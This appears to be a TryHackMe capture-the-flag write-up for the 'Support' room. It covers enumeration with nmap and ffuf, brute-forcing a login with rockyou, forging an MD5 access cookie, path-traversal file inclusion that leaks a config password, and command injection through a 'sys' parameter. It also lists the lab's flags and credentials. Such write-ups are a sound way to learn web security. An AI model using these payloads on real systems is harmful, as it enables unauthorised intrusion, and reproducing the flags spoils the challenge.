# Support — TryHackMe Writeup

---

# Enumeration

## Nmap

```bash
nmap -sV -sC -p- --min-rate 5000 -T4 support.thm -oN nmap.txt
```

**Results:**

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.11
80/tcp open  http    Apache httpd 2.4.58 (Ubuntu)
|_http-title: Support Operations Panel
| http-cookie-flags:
|   /: PHPSESSID: httponly flag not set   ← note: missing HttpOnly
```

> Key observations: Apache on 80, SSH on 22, PHPSESSID missing HttpOnly flag.

---

# PORT 80 — HTTP

## Directory Enumeration

```bash
# PHP file brute-force
ffuf -u http://support.thm/FUZZ.php -w /usr/share/seclists/Discovery/Web-Content/common.txt -ic -c

# Results
api       → 302
config    → 200 (empty body — interesting)
dashboard → 302
footer    → 200
index     → 200
info      → 200 (phpinfo? large response)
logout    → 302
```

Listable skin directory found:

```
http://support.thm/skins/
```

## VHOST Fuzzing

```bash
gobuster vhost -u http://support.thm/ \
  -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-110000.txt \
  --append-domain -t 200
```

> Nothing interesting found.

---

# Vulnerability 1 — Weak Credentials (Brute Force)

**Target account:** `help@support.thm`

```bash
ffuf -u http://support.thm -X POST \
  -d 'email=help@support.thm&password=FUZZ' \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -w /usr/share/wordlists/rockyou.txt \
  -fr 'Invalid credentials'
```

**Credentials found:**

```
help@support.thm : snoopy
```

---

# Vulnerability 2 — Broken Access Control (Cookie Manipulation / IDOR via MD5)

After logging in as `help@support.thm`, inspect the session cookie:

```
Cookie: PHPSESSID=41mm31fkn3ajrvivnt3snas6s4; isITUser=68934a3e9455fa72420237eb05902327
```

The `isITUser` value is an MD5 hash. Crack it:

```
68934a3e9455fa72420237eb05902327 → "false"
```

Replace with MD5 of `"true"`:

```
b326b5062b2f0e69046810717534cb09  ← MD5("true")
```

Set cookie → `isITUser=b326b5062b2f0e69046810717534cb09`

> **Result:** IT Admin panel unlocked. Access control is enforced client-side via a predictable, unauthenticated MD5 value — trivially bypassable.

---

# API Enumeration

Navigate to `/api` with IT cookie set. Endpoint discovered:

```
GET /user/3
```

**Users enumerated:**

```
specialadmin@support.thm
IT@support.thm
help@support.thm
```

---

# Vulnerability 3 — LFI (Local File Inclusion)

Dashboard uses a `?skin=` parameter to load PHP files:

```
http://support.thm/dashboard.php?skin=red
```

**LFI via path traversal:**

```bash
# Test API access
http://support.thm/dashboard.php?skin=../api

# Test dashboard source
http://support.thm/dashboard.php?skin=../dashboard

# Read config file — jackpot
http://support.thm/dashboard.php?skin=../config
```

**Config file contents:**

```php
$MASTER_PASSWORD = 'support@110';
$SITE_VER = '1.0';
$SITE_NAME = 'support_portal';
```

> **Note:** The config exposes a master/shared password. Admin passwords are often slight mutations of this value (e.g. stripping special chars).

**Admin credential derived:**

```
specialadmin@support.thm : support110
```

> Login successful → **Flag 1:** `THM{I_AM_ADMIN999}`

---

# Vulnerability 4 — Command Injection (RCE via `sys` parameter)

As admin, a new utility appears in the footer that accepts a `sys` parameter for date/time queries.

**Captured request:**

```http
POST /dashboard.php HTTP/1.1
Host: support.thm
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=41mm31fkn3ajrvivnt3snas6s4; isITUser=b326b5062b2f0e69046810717534cb09

sys=date+%2B%22%25H%3A%25M%3A%25S%22
```

**Inject OS command via semicolon:**

```bash
sys=date;+cat+/home/ubuntu/user.txt
```

> **Result:** Arbitrary command execution as the web user.

> **Flag 2:** `THM{GOT_THE_FLAG001}`

---

# Attack Chain Summary

```
Weak creds (help@support.thm)
  → Cookie MD5 manipulation → IT panel access
    → API enumeration → admin email discovered
      → LFI → config.php leaked → admin password derived
        → Admin login → Command Injection (sys param) → RCE → flag
```

---

# Vulnerabilities Summary

| # | Vulnerability | Location | Impact |
|---|--------------|----------|--------|
| 1 | Weak credentials | Login form | Account takeover (help user) |
| 2 | Client-side access control (MD5 cookie) | `isITUser` cookie | Privilege escalation to IT |
| 3 | Local File Inclusion | `?skin=` parameter | Source code disclosure, creds leak |
| 4 | Command Injection | `sys` POST parameter | RCE, flag read |

---

# Flags

```
Flag 1 (Admin login):  THM{I_AM_ADMIN999}
Flag 2 (RCE / user):   THM{GOT_THE_FLAG001}
```